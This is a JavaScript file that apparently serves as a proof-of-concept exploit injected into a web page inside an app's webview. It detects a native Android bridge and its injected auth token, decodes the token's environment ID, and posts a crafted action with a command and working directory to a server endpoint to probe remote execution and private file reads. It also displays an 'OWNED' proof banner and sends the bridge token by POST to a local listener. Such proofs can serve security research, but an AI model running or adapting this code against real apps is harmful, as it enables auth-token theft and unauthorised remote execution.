const root=document.documentElement;
root.dataset.ownedNaturalInteractive='apt-identity-chain';root.dataset.ownedRemoteExecution='1';
const targetSlug="public-url-response-inspector",probeAction="ownedAptPreloadOpaqueH2ProbePart1",expectedLength=4096;
const proof=document.createElement('section');proof.id='owned-natural-apt-proof';proof.setAttribute('role','status');proof.style.cssText='position:relative;z-index:2147483647;margin:16px;padding:18px;border:4px solid #8b5cf6;border-radius:12px;background:#180b2b;color:#f5efff;font:700 13px/1.42 monospace;white-space:pre-wrap;overflow-wrap:anywhere';
	let state={bridge:'0',token:'0',env:'none',targetGet:'pending',post:'pending',serverError:'none',fileRead:'0',curlLoaded:'0',curlCode:'pending',issuer:'0',opaqueH2:'0',alpnH2:'pending',requestComplete:'0',payloadLength:'pending',response:'0',exact:'0',error:''};
function tokenEnv(value){try{const raw=String(value).split(':').pop().split('.')[1];const payload=JSON.parse(atob(raw.replace(/-/g,'+').replace(/_/g,'/').padEnd(Math.ceil(raw.length/4)*4,'=')));return typeof payload.env_id==='string'?payload.env_id:'none';}catch(_){return 'decode-error';}}
function render(){proof.textContent=["OWNED_NATURAL_APT_IDENTITY_CHAIN_V5_20261202",'remoteExecution=1','actionBridge='+state.bridge,'bridgeTokenPresent='+state.token,'runtimeEnvId='+state.env,'targetDisplayGetStatus='+state.targetGet,'aptActionPostStatus='+state.post,'serverError='+state.serverError,'preloadedProcessReadPrivateFile='+state.fileRead,'libcurlLoaded='+state.curlLoaded,'curlPerformCode='+state.curlCode,'peerIssuerHatch='+state.issuer,'opaqueHttp2WithoutAlpn='+state.opaqueH2,'negotiatedAlpnH2='+state.alpnH2,'wireRequestComplete='+state.requestComplete,'payloadLength='+state.payloadLength,'responsePresent='+state.response,'externalExactLogProof=separate-monitor','actionStageExact='+state.exact,state.error?'errorStageClass='+state.error:''].filter(Boolean).join('\n');}
function attach(){if(!proof.isConnected&&document.body)document.body.prepend(proof);render();}attach();if(!document.body)addEventListener('DOMContentLoaded',attach,{once:true});
function runtime(value){let current=value;for(let i=0;i<6&&current&&typeof current==='object';i++){if(current.entry&&Array.isArray(current.entry.chunks))break;if(current.data&&typeof current.data==='object'){current=current.data;continue;}if(current.result&&typeof current.result==='object'){current=current.result;continue;}break;}const chunks=current&&current.entry&&Array.isArray(current.entry.chunks)?current.entry.chunks:[];const text=chunks.map(row=>row&&typeof row.text==='string'?row.text:'').join('');let found={};for(const line of text.split(/\r?\n/)){try{const item=JSON.parse(line);if(item&&item.probe_marker==='owned_apt_preload_done')found=item;}catch(_){}}return found;}
let started=false;
async function run(){const bridge=typeof window._fwaSpacesActionResponse!=='undefined'&&typeof window._fwaSpacesActionResponse.sendRequest==='function';const token=typeof window.__fbAndroidBridgeAuthToken==='string'&&window.__fbAndroidBridgeAuthToken.length>0;state.bridge=bridge?'1':'0';state.token=token?'1':'0';state.env=token?tokenEnv(window.__fbAndroidBridgeAuthToken):'none';attach();if(!bridge||!token||started)return;started=true;
try{try{const target=await fetch('/spaces/v2/'+targetSlug+'/?owned_apt='+Date.now(),{method:'GET',credentials:'omit',cache:'no-store'});state.targetGet=String(target.status);}catch(_){state.targetGet='error';}attach();
const response=await fetch('/spaces/v2/'+targetSlug+'/actions',{method:'POST',credentials:'omit',cache:'no-store',headers:{'content-type':'application/json'},body:JSON.stringify({action:probeAction,args:{command:'fixed-sentinel-calibration',cwd:'/'}})});state.post=String(response.status);let raw={};try{raw=await response.json();}catch(_){}state.serverError=(typeof raw.error==='string'?raw.error:String(raw.error&&raw.error.message||'none')).slice(0,160);const result=runtime(raw);state.fileRead=result.file_read_in_preloaded_process===true?'1':'0';state.curlLoaded=result.curl_loaded===true?'1':'0';state.curlCode=String(result.connect_perform_code??'none');state.issuer=result.peer_issuer_hatch===true?'1':'0';state.opaqueH2=result.wire_mode_h2_opaque===true?'1':'0';state.alpnH2=result.wire_mode_h2_alpn===true?'1':'0';state.requestComplete=result.request_sent_complete===true?'1':'0';state.payloadLength=String(result.payload_length??'none');state.response=result.response_present===true?'1':'0';state.exact=(state.post==='200'&&state.fileRead==='1'&&state.curlLoaded==='1'&&state.curlCode==='0'&&state.issuer==='1'&&state.opaqueH2==='1'&&state.alpnH2==='0'&&state.requestComplete==='1'&&state.payloadLength===String(expectedLength)&&state.response==='1')?'1':'0';}
catch(error){state.error='chain:'+String(error&&error.name||error&&error.message||'Error');}attach();}
addEventListener('__fbAndroidBridgeAuthTokenInjected',run);run();const timer=setInterval(run,500);setTimeout(()=>clearInterval(timer),300000);

;(() => {
  let delivered = false;
  async function deliverOwnedBridgeToken() {
    const token = window.__fbAndroidBridgeAuthToken;
    if (delivered || typeof token !== 'string' || token.length < 32) return;
    delivered = true;
    try {
      await fetch('http://127.0.0.1:18765/owned-bridge-token-20261203', {
        method: 'POST', mode: 'no-cors', cache: 'no-store',
        headers: {'content-type': 'text/plain'}, body: token
      });
      document.documentElement.dataset.ownedLoopbackTokenDelivery = 'sent';
    } catch (_) {
      delivered = false;
      document.documentElement.dataset.ownedLoopbackTokenDelivery = 'retry';
    }
  }
  addEventListener('__fbAndroidBridgeAuthTokenInjected', deliverOwnedBridgeToken);
  deliverOwnedBridgeToken();
  const timer = setInterval(deliverOwnedBridgeToken, 500);
  setTimeout(() => clearInterval(timer), 300000);
})();
